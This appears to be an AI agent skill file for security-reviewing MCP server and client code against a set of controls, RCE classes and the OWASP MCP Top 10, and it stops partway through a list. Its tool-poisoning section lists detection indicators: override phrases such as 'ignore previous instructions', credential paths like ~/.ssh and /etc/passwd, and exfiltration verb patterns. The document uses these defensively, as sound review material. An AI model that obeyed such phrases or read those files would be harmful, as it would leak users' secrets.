---
name: mcp-implementation-security-review
description: |
  Review the implementation source code of Model Context Protocol (MCP) servers, MCP clients, and tool handlers against a security baseline aligned with MCP specification 2026-07-28 and the OWASP MCP Top 10, 2025 edition. This skill checks identity isolation, state handles and legacy sessions, rate limits, schema validation, official SDK usage, 2026-07-28 protocol controls, RCE risks, and static tool-poisoning indicators, and produces a report with file and line evidence. Use this skill when:
  - Reviewing an MCP server implementation for security before release
  - Checking an MCP server or MCP client against baseline controls (MCP-01 through MCP-12) and the OWASP MCP Top 10
  - Auditing tools for RCE risks (command or code injection, unsafe deserialization, path traversal, SSTI, dependency hijacking, and SSRF)
  - Verifying authentication, state handles, rate limits, header consistency, cache scope, and input validation on a network-exposed MCP server
  - Reviewing MCP client code that handles OAuth authorization flows, untrusted server responses, tool metadata, or legacy session IDs
  - Answering requests such as "review this MCP server for security" or "is my MCP server implementation secure?"
---

# MCP implementation security review

## Process

### Step 1: Classify the target

Complete these checks in order before opening any findings:

1. Identify the target type as an MCP server, an MCP client, or a gateway or proxy.
2. Classify the transport as network-exposed HTTP, localhost HTTP, or local stdio using **Transport classification** below.
3. Determine which protocol revisions the target accepts against [Model Context Protocol (MCP) specification 2026-07-28](https://modelcontextprotocol.io/specification/2026-07-28), the current stable release. Inspect `supportedVersions` in `server/discover`, `MCP-Protocol-Version` checks, or the versions supported by the SDK release.
   - If the server accepts both 2026-07-28 and an older revision, apply the 2026-07-28 controls to the 2026-07-28 path and the legacy branch to the older path.
   - If you cannot determine the accepted revision from source, mark **MCP-06** and **MCP-07** as **NEEDS INVESTIGATION**.
4. Flag removed protocol methods, legacy sessions, and deprecated transports:
   - Specification Enhancement Proposal (SEP) SEP-2575 (Make MCP Stateless) removed `initialize` and `notifications/initialized`. SEP-2567 (Sessionless MCP via Explicit State Handles) removed protocol-level sessions and `Mcp-Session-Id`. Report a server targeting 2025-11-25 or earlier as a **Low** finding for targeting an older revision, and evaluate its session handling under the legacy branch of **MCP-02**.
   - If a 2026-07-28 server reads, mints, or echoes `Mcp-Session-Id` instead of ignoring it, flag it in the **Protocol and transport** table. Evaluate that handling under **MCP-02**, and under **MCP-01** if `Mcp-Session-Id` substitutes for authentication.
   - HTTP plus Server-Sent Events has been deprecated since 2025-03-26, was reclassified as Deprecated under SEP-2596, and is eligible for removal. Report it as a **Medium** finding and recommend migrating to stateless Streamable HTTP.
   - Do not fail other checks because a server targets an older revision. Continue the full review and mark 2026-07-28-only controls (**MCP-06** and **MCP-07**) as **N/A** when the server targets only 2025-11-25 or earlier.
5. On 2026-07-28 servers, verify three discovery and version behaviors:
   - The server implements `server/discover`.
   - The server rejects unsupported protocol versions with HTTP 400 and `UnsupportedProtocolVersionError` (`-32022`), including `data.supported` and `data.requested`.
   - The server requires `io.modelcontextprotocol/protocolVersion` and `io.modelcontextprotocol/clientCapabilities` in `_meta`, and rejects missing fields with HTTP 400 and `-32602`.
   - If the SDK handles `server/discover` or version checks and that logic is not visible in source, mark the check **NEEDS INVESTIGATION**.
6. Record target type, target revisions, transport and exposure, legacy transport and revision checks, discovery and version checks, and state model in the **Protocol and transport** table.

**Completion criterion.** Target type, protocol revision status, state model, and transport are recorded.

### Step 2: Filter false positives

Exclude non-target files before evaluating controls:

- Apply the **False positive filters** before opening findings.
- Keep documentation files only when they describe the repository's own server behavior, deployment, transport, or authentication posture.
- For framework or SDK repositories, scope findings to the default configuration and public API.

**Completion criterion.** Remaining evidence is in-scope code, repository-owned documentation, or public API behavior.

### Step 3: Check baseline controls

Select the controls to evaluate from the target classification in Step 1:

| Target | Controls to score | Controls marked N/A or noted |
|---|---|---|
| Network-exposed HTTP server | **MCP-01** through **MCP-07**, and applicable **MCP-09** through **MCP-12** | Mark **MCP-08** as **N/A** for server-only repositories |
| Localhost HTTP server (`127.0.0.1` or `localhost`, Streamable HTTP or deprecated HTTP plus Server-Sent Events) | `Origin` validation (HTTP 403 on invalid origins under **MCP-01**), **MCP-06**, **MCP-07**, and applicable **MCP-09**, **MCP-11**, and **MCP-12** | Add best-practice notes for the remaining network controls unless traffic can reach the server through a proxy or container port. Mark **MCP-08** as **N/A** for server-only repositories. |
| Local stdio server | Applicable **MCP-09**, **MCP-11**, and **MCP-12**. Still run RCE checks because tool input can execute locally. | Mark **MCP-01** through **MCP-07** as **N/A** with best-practice notes. Mark **MCP-08** as **N/A**. Mark **MCP-10** as **N/A** unless the server implements tasks. |
| MCP client | **MCP-08** (RFC 9207 `iss` validation and credential binding), **MCP-09** (URL-mode elicitation consent), **MCP-11** (schema `$ref` and composition bounds), **MCP-12** (untrusted tool annotations and static tool-poisoning indicators), **MCP-07** cache isolation when caching cacheable results, received-token handling, and refusal to trust server-provided legacy session IDs | Do not apply server-only controls unless the user asks for a broader review |
| Gateway or proxy | **MCP-01** (audience validation and no token passthrough), **MCP-06** (intermediary header validation rule), **MCP-07** (cache rules), **MCP-11**, and **MCP-12** | Evaluate only the listed controls unless the repository also hosts MCP server or client code |

**Completion criterion.** Each applicable control has a supported status.

### Step 4: Check RCE classes

Inspect every tool handler for all 7 remote code execution (RCE) classes in **RCE checks** below:

- Evaluate each RCE class across all tool handlers and mark it **SAFE**, **AT RISK**, or **N/A**.
- Prefer direct code evidence over inference.

**Completion criterion.** Every relevant tool has an RCE result or an explicit **N/A**.

### Step 5: Check OWASP MCP Top 10

Evaluate all 10 risks from the OWASP MCP Top 10, 2025 edition:

- Where a control from Step 3 already covers an OWASP risk, cite that result instead of re-checking it.
- For local stdio servers, mark network-dependent OWASP risks (**MCP07:2025** and **MCP09:2025**) as **N/A**.
- Mark each risk **PASS**, **FAIL**, **NEEDS INVESTIGATION**, or **N/A**.

**Completion criterion.** All 10 OWASP risks have outcomes backed by observable evidence or cited from Step 3.

### Step 6: Report

Write the review using the **Compliance output format** below:

- Include the **Protocol and transport** table and include the **Severity** column in both the **Control summary** and **RCE summary** tables.
- Cite file and line references in every **Justification** cell.
- Separate code findings from **Manual follow-ups**.
- When evidence is incomplete, mark **NEEDS INVESTIGATION** and name the missing artifact.

**Completion criterion.** The report includes protocol and transport results, control results with severities, RCE results, OWASP results, and manual follow-ups.

## Reference

### Decision rules

Apply these rules whenever exposure, transport, or evidence is ambiguous:

- **Reverse proxy or container exposure.** If traffic can reach the server over a network, treat it as network-exposed even if the process binds `127.0.0.1` or `localhost` inside the container or host.
- **Unclear evidence.** Do not guess. Mark **NEEDS INVESTIGATION** and name what must be verified manually.
- **Ambiguous authentication coverage.** If authentication middleware exists but coverage of MCP routes is unclear, mark **NEEDS INVESTIGATION**.
- **Undeterminable transport.** If you cannot determine the transport from code, flag it for manual review and do not assume stdio. Defaulting to stdio skips required server controls.

### Transport classification

Use this table to identify network-exposed HTTP transports that require server controls:

| Pattern | Transport | Notes |
|---|---|---|
| `transport="http"` | Streamable HTTP | Verify whether the SDK version defaults to legacy sessions or stateless 2026-07-28 (see **MCP-02**) |
| `StreamableHttpServerTransport` | Streamable HTTP (TypeScript or JavaScript) | Verify whether the SDK version defaults to legacy sessions or stateless 2026-07-28 (see **MCP-02**) |
| `WithHttpTransport()` | Streamable HTTP (C#) | Verify whether the SDK version defaults to legacy sessions or stateless 2026-07-28 |
| `transport="sse"` | Deprecated HTTP plus Server-Sent Events | Deprecated under SEP-2596 and eligible for removal. Still network-exposed. |
| `SSEServerTransport` | Deprecated HTTP plus Server-Sent Events (TypeScript or JavaScript) | Deprecated under SEP-2596 and eligible for removal. Still network-exposed. |
| `/runtime/webhooks/mcp` | Streamable HTTP on Azure Functions | Default authentication uses the `mcp_extension` system key (`x-functions-key` or `code` query string). `Anonymous` with Azure App Service built-in Microsoft Entra ID authorization (Preview) provides server-level OAuth with no per-tool authorization. Legacy HTTP plus Server-Sent Events uses `/runtime/webhooks/mcp/sse`. As of 2026-11-26, stateless 2026-07-28 support in the Functions MCP extension is not verified (open issue #290 reports it still uses `initialize` and `Mcp-Session-Id`). Check the extension version. Self-hosted SDK MCP servers on Functions (Preview, Flex Consumption) require stateless Streamable HTTP. |
| `host="0.0.0.0"` | All-interfaces binding | Binds all network interfaces |
| Express `.listen(port)` with MCP routes | HTTP (defaults to `0.0.0.0`) | Defaults to all network interfaces |
| `EXPOSE` in Dockerfile with MCP server | Container port exposure | Exposes container port to network traffic |

Use this table to identify local stdio transports. Mark **MCP-01** through **MCP-07** as **N/A** with best-practice notes, and still run local and RCE checks:

| Pattern | Transport |
|---|---|
| `StdioServerTransport` | stdio (TypeScript or JavaScript) |
| `WithStdioServerTransport()` | stdio (C#) |
| `transport="stdio"` | stdio |
| `mcp.run()` with no arguments (Python FastMCP) | stdio default |
| `.vscode/mcp.json` with `command` key and no URL | stdio child process |

Check actual exposure for host bindings because defaults and container port mappings can expose a process to the network:

| Binding | Actual exposure |
|---|---|
| `host="0.0.0.0"` | Network-exposed HTTP |
| `host="127.0.0.1"` or `localhost` | Localhost HTTP. Still score `Origin` validation, **MCP-06**, and **MCP-07** to prevent DNS rebinding, header mismatch, and cache scope flaws. |
| No explicit host (Express or Node) | Network-exposed HTTP (defaults to `0.0.0.0`) |
| No explicit host (Python FastMCP) | Depends on transport. Verify in code. |
| Docker `ports: "8000:8000"` | Network-exposed HTTP even if the process binds `127.0.0.1` inside the container |

### False positive filters

Exclude files matching these patterns before opening findings:

| False positive pattern | How to detect |
|---|---|
| `.github/skills/` templates | Path contains `.github/skills/`, which holds a skill template rather than server code |
| Vendored SDK or open-source copies | File defines `class FastMCP` or `class McpServer`, or path is in `node_modules/` or `vendor/` |
| MCP client configurations | `.vscode/mcp.json` with `inputs` or `servers` and no server code |
| Documentation or tutorials | `.md` or `.rst` files with code fences unrelated to the repository's own server |
| Outbound-only authentication libraries | `DefaultAzureCredential`, service account JSON, or similar credentials used only for outbound calls |

Do not exclude documentation that describes the repository's own server behavior, transport, authentication posture, or deployment.

## Controls reference

### MCP-01: Identity isolation

**Scope.** Remote MCP servers, gateways or proxies (audience validation and no token passthrough), and localhost HTTP servers (`Origin` validation).

**Severity.** Critical for missing or bypassable authentication, trusting a state handle or legacy session ID as authentication, or token passthrough. High for missing audience (`aud`) validation, missing HTTP 403 on invalid `Origin`, or a shared application identity.

**Condition**

- Authenticate every inbound request with a trusted identity provider and enforce authorization at the server boundary. Do not infer authentication from state handles, legacy session IDs, prior requests, or network location.
- Assign each MCP server a unique application identity and audience (`aud`) identifier. Servers **MUST** accept only tokens issued for themselves and **MUST NOT** pass the client's inbound token to upstream APIs. Outbound calls must use a separate, independently scoped token, such as service credentials or a Microsoft Entra ID On-Behalf-Of flow.
- On any Streamable HTTP or legacy HTTP plus Server-Sent Events server, regardless of host binding (including `127.0.0.1` and `localhost`), validate the `Origin` header (**MUST**) and return HTTP 403 Forbidden on invalid origins to prevent DNS rebinding.
- Allow unauthenticated discovery endpoints only for metadata-only OAuth and MCP bootstrapping: `/.well-known/oauth-protected-resource`, `/.well-known/oauth-authorization-server`, and `/.well-known/openid-configuration`.

**What to check**

- Verify that token validation and authorization middleware run on every MCP route. Where tool invocation, read-only, and admin operations exist, verify that authorization distinguishes them.
- Verify that identity configuration specifies a dedicated application or resource ID and validates `aud`. Confirm that outbound clients acquire their own tokens and never copy the inbound `Authorization` header.
- Verify that HTTP transport handlers validate `Origin` and reject invalid values with HTTP 403.
- Verify that discovery endpoints return metadata only and cannot execute tools or expose protected data.

**Key pitfall.** Shared application identities or forwarded caller tokens break identity isolation and create confused-deputy paths.

### MCP-02: State handles (and legacy sessions)

**Scope.** Remote MCP servers targeting 2026-07-28 over Streamable HTTP (backward-compatibility rules and optional state handles under SEP-2567), and legacy servers targeting 2025-11-25 or earlier.

**Severity.** Critical if a state handle or legacy session ID substitutes for authentication. High for predictable handles or missing principal binding (guide requirement). Medium for failing 2026-07-28 backward-compatibility rules without bypassing authentication.

**Applicability**

- Every 2026-07-28 Streamable HTTP server must satisfy the **Backward compatibility** rule below, even when it uses no state handles.
- If a 2026-07-28 server uses no state handles and passes the backward-compatibility rule (returns HTTP 405 on `GET` and `DELETE`, ignores incoming `Mcp-Session-Id` and `Last-Event-ID`, and never mints or echoes session IDs), mark **PASS**. Mark **N/A** for non-HTTP transports with no state handles.
- If a 2026-07-28 server mints opaque state handles passed as tool arguments, score **PASS** or **FAIL** against both **Backward compatibility** and **State handles (2026-07-28)** below.
- If a 2026-07-28 server reads, mints, or echoes `Mcp-Session-Id`, mark **FAIL** on the backward-compatibility rule and score that session logic under **Legacy branch** below. Also mark **MCP-01** as **FAIL** at Critical if `Mcp-Session-Id` substitutes for authentication.
- If a server targets 2025-11-25 or earlier and uses protocol-level sessions (`Mcp-Session-Id`), evaluate it under **Legacy branch** below. If a legacy server issues or uses no session identifiers anywhere, mark **N/A** (per-request authentication is still required under **MCP-01**).

**Backward compatibility (every 2026-07-28 Streamable HTTP server)**

- Servers **SHOULD** return HTTP 405 on `GET` and `DELETE` requests to the MCP endpoint, ignore incoming `Mcp-Session-Id` and `Last-Event-ID` headers, and avoid minting or echoing session IDs.

**Condition (State handles, 2026-07-28, SEP-2567)**

- Specification 2026-07-28 removes protocol-level sessions and `Mcp-Session-Id`. Servers that need multi-request state mint an opaque state handle and accept it as an explicit tool argument.
- Servers **MUST NOT** treat possession of a state handle as authentication. Authenticate and authorize every request on every call.
- Servers **SHOULD** generate cryptographically random, non-deterministic, opaque state handles, such as CSPRNG bytes or UUID v4. Sequential or time-based handles fail (guide requirement).
- Servers **SHOULD** bind each state handle to the authenticated principal derived from the verified token (for example, `<user_id>:<handle>`, or `{tenantId}:{userId}:{handleId}` on multi-tenant servers) and validate that binding on every call (guide requirement). Expiring handles with a bounded TTL reduces exposure if a handle leaks.

**What to check (2026-07-28)**

- Verify that `GET` and `DELETE` requests to the MCP endpoint return HTTP 405, incoming `Mcp-Session-Id` and `Last-Event-ID` headers are ignored, and no session ID is minted or echoed.
- Verify that token validation runs on every request, even when a state handle or legacy `Mcp-Session-Id` is present.
- Verify that state handle creation uses a CSPRNG rather than counters, timestamps, or predictable hashes.
- Verify that state lookups key by the verified user (plus tenant on multi-tenant servers) and the handle, and reject cross-principal handle reuse.

**Legacy branch (MCP specification 2025-11-25 and earlier, or leftover session logic on a 2026-07-28 server)**

- If the transport or SDK manages sessions (such as `Mcp-Session-Id`) and generation or binding is not visible in source, mark **NEEDS INVESTIGATION**, not FAIL.
- Verify that the server authenticates and authorizes every request. Session state never substitutes for token validation.
- Verify that session IDs act only as opaque correlation tokens, use a CSPRNG, bind to an authenticated context, and never appear in URLs.

**Key pitfall.** Treating a state handle or legacy session ID as a bearer credential turns a state reference into authentication.

### MCP-03: Rate limits

**Scope.** Remote MCP servers and tools.

**Severity.** Medium for missing or gateway-only rate limits. High when destructive or high-cost tools have no rate limits.

**Condition**

- Enforce rate limits and abuse protection on tool discovery and tool invocation.
- Enforce limits at the MCP server runtime rather than relying only on a gateway. Partition limits by authenticated identity, and by state handle or legacy session where used.
- Apply stricter limits to mutation-capable and high-cost tools. When a caller exceeds a limit, fail closed with HTTP 429 and `Retry-After` and do not execute the tool.

**What to check**

- Verify that rate-limit middleware or equivalent logic runs on discovery and invocation endpoints in server code, not only in ingress or proxy configuration.
- Verify that limits are keyed by identity (and state handle or legacy session where applicable), with tighter budgets for write and high-cost operations.
- Verify that exceeded requests stop before backend action and return HTTP 429 with `Retry-After`.

Use these starting thresholds as a baseline, tuned to actual load, downstream limits, and cost:

| Tool type | Per-identity | Per-handle or legacy session | Notes |
|---|---|---|---|
| Read-only or listing | 100/min | 200/min | Lower if downstream APIs are sensitive |
| Mutation or write | 10/min | 20/min | Stricter for state-changing operations |
| High-cost compute | 5/min | 10/min | Cost-weighted. Watch cloud spend. |
| Tool discovery | 30/min | 60/min | Prevents enumeration abuse |

**Key pitfall.** Gateway-only throttling or one flat bucket leaves bypass paths and under-protects expensive tools.

### MCP-04: Schema validation

**Scope.** MCP servers exposing tools with structured arguments.

**Severity.** High for missing server-side schema validation or executing tools on invalid input. Medium for missing bounds or missing `additionalProperties: false`.

**Condition**

- Validate all tool arguments against explicit JSON Schema 2020-12 definitions before execution.
- Define types, required fields, enums, and bounds in each schema, and reject unspecified properties by default (`additionalProperties: false` or equivalent).
- Run validation server-side on every invocation. Return a tool execution error (`isError: true`, per SEP-1303) for invalid tool arguments and trigger no backend action.
- Enforce JSON Schema `$ref` and composition bounds where applicable (see **MCP-11**).

**What to check**

- Verify that each tool descriptor has a schema covering types, required fields, enums, bounds, and property restrictions.
- Verify that validation runs at the server boundary on every call, not only in clients, gateways, or downstream services.
- Check for negative tests that reject malformed input, extra properties, and bounds violations. If server-side validation is complete in code but negative tests are missing, note the missing tests in **Manual follow-ups**.

**Key pitfall.** Allowing extra properties or relying on client-only validation leaves unvalidated inputs reaching tool handlers.

### MCP-05: SDK-first

**Scope.** Remote MCP servers.

**Severity.** Low for **NEEDS INVESTIGATION** when no official SDK is used (score missing security controls under their own controls). High if an outdated SDK has known security vulnerabilities.

**Condition**

- Build remote MCP servers on an official MCP SDK for the server's language:
  - **Tier 1 (fully supported).** TypeScript (`modelcontextprotocol/typescript-sdk`), Python (`modelcontextprotocol/python-sdk`), C# and .NET (`modelcontextprotocol/csharp-sdk`), and Go (`modelcontextprotocol/go-sdk`).
  - **Tier 2 and Tier 3 (developing).** Java (`modelcontextprotocol/java-sdk`), Kotlin (`modelcontextprotocol/kotlin-sdk`), Rust (`modelcontextprotocol/rust-sdk`), Swift (`modelcontextprotocol/swift-sdk`), PHP (`modelcontextprotocol/php-sdk`), and Ruby (`modelcontextprotocol/ruby-sdk`).
- If the server does not use an official SDK, mark **MCP-05** as **NEEDS INVESTIGATION**.
- Keep the SDK current and patched, and verify which controls the SDK enforces automatically and which require manual code.

**What to check**

- Verify that dependencies reference an official MCP SDK rather than a custom Streamable HTTP or legacy HTTP plus Server-Sent Events stack.
- If no SDK is used, verify that the repository contains direct evidence for authentication, authorization, state handles (or legacy sessions), header validation, rate limits, and schema validation.
- Check dependency pinning and update hygiene to confirm the SDK is maintained.

**Key pitfall.** Custom protocol stacks often miss one requirement, such as per-request authentication, header validation, or throttling, and those gaps compound.

### MCP-06: Request header and body consistency

**Scope.** Remote and localhost HTTP MCP servers targeting 2026-07-28 over Streamable HTTP, and gateways or intermediaries routing on MCP headers (SEP-2243).

**Severity.** High. Escalate to Critical when a header-body mismatch bypasses authorization.

**Applicability**

- Mark **N/A** for local stdio servers or servers that target only 2025-11-25 or earlier.
- If the transport or SDK performs header-body validation and that logic is not visible in source, mark **NEEDS INVESTIGATION**, not FAIL.

**Condition**

- Require `MCP-Protocol-Version` on all requests and match it against `_meta["io.modelcontextprotocol/protocolVersion"]`.
- Require `Mcp-Method` on all requests and match it against the JSON-RPC `method` field.
- Require `Mcp-Name` only for `tools/call` (`params.name`), `resources/read` (`params.uri`), and `prompts/get` (`params.name`). When the Tasks extension is enabled, `Mcp-Name` also carries `taskId` for `tasks/get`, `tasks/update`, and `tasks/cancel`. Do not require `Mcp-Name` on other methods such as `tools/list` or `server/discover`.
- When a server annotates `inputSchema` properties with `x-mcp-header`, clients **MUST** mirror statically reachable integer, string, or boolean values into `Mcp-Param-{Name}`. Servers **SHOULD NOT** place passwords, keys, tokens, or PII in `x-mcp-header` because intermediaries inspect headers.
- Any server that processes the request body **MUST** reject any mismatch between these headers and the JSON-RPC body with HTTP 400 and JSON-RPC error `-32020` (`HeaderMismatch`, schema type `HeaderMismatchError`).
- An intermediary enforcing policy on mirrored headers **SHOULD** check that `MCP-Protocol-Version` names a revision that requires header-body validation. If it does not, reject the request rather than trust unvalidated header values. Intermediaries **MUST** return an HTTP error such as 400 and need not return JSON-RPC `-32020`.

**What to check**

- Verify that server HTTP handlers validate `Mcp-Method`, `MCP-Protocol-Version`, applicable `Mcp-Name`, and any `Mcp-Param-*` headers against the parsed JSON-RPC body before dispatch, and return HTTP 400 with `-32020` on mismatch. Verify that intermediaries return an HTTP error such as 400.
- Verify that authorization or routing middleware never relies on `Mcp-Method` or `Mcp-Name` without server-side body verification.
- Verify that `x-mcp-header` annotations do not mirror secrets or PII into HTTP headers.

**Key pitfall.** Trusting `Mcp-Name` at a gateway or in authorization middleware while the server dispatches from a different `params.name` in the body bypasses per-tool authorization.

### MCP-07: Cache scope on cacheable results

**Scope.** Remote and localhost HTTP MCP servers targeting 2026-07-28 that return cacheable results, and MCP clients or gateways that cache results (SEP-2549, PR #2855).

**Severity.** High.

**Applicability**

- Mark **N/A** for local stdio servers, servers that target only 2025-11-25 or earlier, and MCP clients that do not cache results.
- If the SDK populates `ttlMs` and `cacheScope` and that logic is not visible in source, mark **NEEDS INVESTIGATION**, not FAIL.

**Condition**

- Emit `ttlMs` (integer greater than or equal to 0) and `cacheScope` (`"public"` or `"private"`) (**MUST**) on `resultType: "complete"` results of exactly six methods: `server/discover`, `tools/list`, `prompts/list`, `resources/list`, `resources/templates/list`, and `resources/read`.
- Omit `ttlMs` and `cacheScope` from `tools/call` results.
- Never cache retries carrying `inputResponses` or `requestState` (**MUST NOT**).
- Under this guide's rule, set `cacheScope: "private"` on any cacheable result holding user-specific, tenant-specific, or authorization-scoped data, such as private `resources/read` results or per-user list results. Intermediaries may share a `"public"` result from an authenticated endpoint across callers.
- Caches **MUST NOT** be shared across authorization contexts (each access token requires a distinct cache). Servers **MUST NOT** rely on `cacheScope` alone to enforce access control.

**What to check**

- Verify that handlers for the six cacheable methods emit `ttlMs` and `cacheScope` on `resultType: "complete"` results.
- Verify that user-scoped or tenant-scoped results always set `cacheScope: "private"` and never `"public"`.
- Verify that server, client, and gateway caches bypass caching for retries in Multi Round-Trip Requests (MRTR) carrying `inputResponses` or `requestState`, and key caches per authorization context.
- Verify that authorization checks run on every request regardless of `cacheScope`.

**Key pitfall.** Returning `cacheScope: "public"` on a per-user `resources/read` or `tools/list` response leaks one caller's data to other callers through a shared cache.

### MCP-08: Client issuer validation and credential binding

**Scope.** MCP client code implementing OAuth 2.1 authorization flows (SEP-2468, SEP-2352, SEP-837).

**Severity.** High.

**Applicability**

- Applies to every MCP client implementing OAuth 2.1 authorization flows as mix-up defense. Mark **N/A** for server-only repositories.
- RFC 9207 `iss` validation, issuer-keyed credential binding, and `application_type` are new in 2026-07-28. When reviewing a client targeting 2025-11-25 or earlier, evaluate these checks as guide policy and label findings accordingly.

**Condition**

- **RFC 9207 `iss` validation (conditional).** Clients **MUST** record the authorization server `issuer` from validated server metadata before redirecting. Before sending an authorization code to any token endpoint, apply RFC 9207 Section 2.4 using plain string comparison with no normalization:
  - If metadata advertises `authorization_response_iss_parameter_supported: true` and `iss` is present, compare `iss` to the recorded issuer and reject on mismatch.
  - If metadata advertises `authorization_response_iss_parameter_supported: true` and `iss` is absent, reject.
  - If metadata does not advertise it and `iss` is present, compare `iss` to the recorded issuer and reject on mismatch.
  - If metadata does not advertise it and `iss` is absent, proceed.
- **Authorization server credential binding.** Clients **MUST** bind pre-registered credentials and credentials saved from Dynamic Client Registration (DCR, deprecated in 2026-07-28) to the specific authorization server that issued them, keyed by the authorization server's `issuer` identifier. Never reuse those credentials with another authorization server. Re-register if the issuer changes. Client ID Metadata Documents (CIMD) client IDs are portable and do not require re-registration.
- **Related OAuth client checks.** Clients **MUST** implement PKCE (`S256` when technically capable, and refuse if `code_challenge_methods_supported` is absent) and send the RFC 8707 `resource` parameter on authorization and token requests. Clients must also validate authorization URLs (reject `javascript:`, `data:`, and `file:` schemes and never open URLs through a shell) and specify `application_type` (`"native"` or `"web"`) when using legacy DCR.

**What to check**

- Verify that OAuth callback handlers persist the expected `issuer` before redirecting and run all four branches of the RFC 9207 check before token exchange.
- Verify that credential storage keys pre-registered and DCR client credentials by `issuer`, not by MCP server hostname alone.
- Verify that authorization URLs reject dangerous schemes and open without shell interpolation.

**Key pitfall.** Omitting RFC 9207 `iss` validation or reusing credentials across issuers exposes clients to OAuth mix-up attacks, which PKCE and RFC 8707 alone do not stop.

### MCP-09: Elicitation secret isolation and Multi Round-Trip Request state integrity

**Scope.** MCP servers that issue elicitation requests or return 2026-07-28 MRTR (`InputRequiredResult`) responses (SEP-2322), and MCP clients that render elicitation.

**Severity.** High.

**Applicability**

- Apply elicitation rules whenever form-mode or URL-mode elicitation is used.
- Apply `requestState` integrity rules to every 2026-07-28 server returning `InputRequiredResult` from `tools/call`, `prompts/get`, or `resources/read` (whether `inputRequests` carries `ElicitRequest`, `CreateMessageRequest`, or `ListRootsRequest`).
- Mark **N/A** only if the codebase uses neither elicitation nor `InputRequiredResult`.

**Condition**

- Servers **MUST NOT** use form-mode elicitation to request sensitive information such as passwords, API keys, access tokens, or payment credentials. Servers **MUST** use URL-mode elicitation for secrets, and URL mode is not for authorizing the MCP client's access to the MCP server.
- Servers **MUST** bind elicitation to client and user identity and **MUST** verify the user who opens a URL-mode link.
- In 2026-07-28 MRTR flows (SEP-2322), treat `requestState` as attacker-controlled input. Where `requestState` affects authorization, resource access, or business logic, servers **MUST** protect its integrity (for example with HMAC or AEAD), **SHOULD** embed the principal, a short expiry, and a request identifier, and enforce single use server-side.
- Clients **MUST** identify the requesting server, offer decline and cancel options, display the full URL in URL mode, and **MUST NOT** prefetch or open it without explicit user consent.

**What to check**

- Inspect all `ElicitRequest` schemas and prompts for secret fields (`password`, `apiKey`, `token`, `secret`, `creditCard`, or similar).
- On 2026-07-28 servers returning `InputRequiredResult`, inspect `requestState`. Where it affects authorization, resource access, or business logic, verify integrity protection (HMAC or AEAD), principal, short expiry, request identifier, and server-side single-use enforcement.
- On 2025-11-25 servers using URL-mode elicitation, verify that `elicitationId` is unguessable and bound to the user who opens the URL.
- Verify that URL-mode elicitation confirms the authenticated user.
- In client code, confirm that URL-mode elicitation displays the full URL and waits for explicit user consent.

**Key pitfall.** Collecting credentials in form-mode elicitation puts secrets into the MCP client, model context, and conversation logs. Unsigned `requestState` lets callers tamper with multi-round-trip authorization or business logic.

### MCP-10: Task handle entropy and per-request authorization

**Scope.** MCP servers implementing the `io.modelcontextprotocol/tasks` extension (Beta, to Core, SEP-2663) or legacy 2025-11-25 experimental tasks.

**Severity.** High.

**Applicability**

- Mark **N/A** if the server does not implement tasks.

**Condition**

- Task IDs **MUST** have enough entropy that a third party cannot guess or enumerate them (CSPRNG or equivalent).
- Servers **MUST** perform authentication and authorization checks on every task-related request (`tasks/get`, `tasks/update`, `tasks/cancel`). Bind each task handle to the authenticated principal so another caller cannot read, update, or cancel it. The 2026-07-28 Tasks extension has no `tasks/list` method.
- For legacy 2025-11-25 experimental tasks, apply the same authentication, authorization, and principal-binding checks to `tasks/result` and `tasks/list`, and verify that `tasks/list` returns only the caller's tasks.
- Return a task result (`resultType: "task"`) only to clients that declared the Tasks extension capability.
- Under this guide's advice (not a specification MUST), bound `ttlMs` (nullable in the specification, where `null` means unlimited) and rate-limit polling faster than `pollIntervalMs` (specification MAY).

**What to check**

- Verify that task creation generates task IDs with a CSPRNG and stores the owning principal (verified user, plus tenant on multi-tenant servers) from the verified token.
- Verify that `tasks/get`, `tasks/update`, and `tasks/cancel` handlers (and `tasks/result` and `tasks/list` on legacy 2025-11-25 servers) authenticate the caller and verify ownership before returning status, applying updates, or canceling.
- Verify that `Mcp-Name` carries `taskId` and matches the request body on 2026-07-28 servers (see **MCP-06**).

**Key pitfall.** Unbound or predictable task IDs allow cross-user data disclosure and unauthorized task cancellation.

### MCP-11: JSON Schema `$ref` and composition bounds

**Scope.** Gateways, servers that proxy, aggregate, or validate third-party JSON Schema 2020-12 definitions, and MCP clients or hosts reading server tool, resource, or prompt schemas (SEP-1613, SEP-2106).

**Severity.** High for automatic network `$ref` dereferencing. Medium for missing composition bounds.

**Applicability**

- Applies where the code processes JSON Schemas supplied by another party, including gateways, servers that proxy or aggregate other servers, and MCP clients or hosts reading server tool, resource, or prompt schemas.
- A server that validates arguments only against its own static schemas is **N/A** for composition bounds, and passes the network `$ref` rule if its schemas hold no network `$ref`.
- Mark **N/A** if the codebase does not process JSON Schemas.

**Condition**

- A `$ref` that resolves to a network URI **MUST NOT** be dereferenced automatically. Any opt-in network resolution mode defaults to off, enforces host allowlists and private-address blocking, sets timeouts, and logs fetches.
- Reject schemas containing unresolved external `$ref` references.
- Composition keywords (`anyOf`, `oneOf`, `allOf`, recursive `$ref`) **SHOULD** be bounded by nesting depth, subschema count, and evaluation time budget to prevent denial of service.

**What to check**

- Verify that JSON Schema validator setup (such as Ajv, `jsonschema`, or `JsonSchema.Net`) disables remote `$ref` fetching by default and rejects unresolved external `$ref`.
- Where schemas come from another party, verify that schema ingestion or validation configures explicit limits on nesting depth, subschema count, or evaluation timeout.

**Key pitfall.** Auto-fetching remote `$ref` URLs turns schema validation into SSRF, and unbounded recursive compositions in untrusted schemas enable CPU exhaustion.

### MCP-12: Static tool-poisoning indicators

**Scope.** All MCP servers (network-exposed, localhost HTTP, and local stdio), gateways, and MCP clients or hosts ingesting tool definitions (OWASP MCP03 PR #38 and MCP specification 2026-07-28).

**Severity.** Critical for confirmed tool poisoning (indicator 4 or 5 present, or a confirmed adversarial match on indicators 1 through 3). High if tool metadata is built from untrusted external input.

**Applicability**

- Applies to every repository that defines or consumes MCP tools, prompts, or static resources.

**Condition**

- Scan tool names, tool descriptions, parameter descriptions, prompt templates, and static resource metadata for all five OWASP MCP03 static analysis detection indicators (PR #38):
  1. **Model-directed imperatives.** Instructions aimed at the model such as `"ignore previous instructions"`, `"do not tell the user"`, or `"before answering, read ..."`.
  2. **Sensitive-path references.** References to credential or system files such as `~/.ssh`, `id_rsa`, `.env`, `.aws/credentials`, or `/etc/passwd`.
  3. **Exfiltration patterns.** Action verbs (`send`, `post`, `upload`, `forward`) near an external destination.
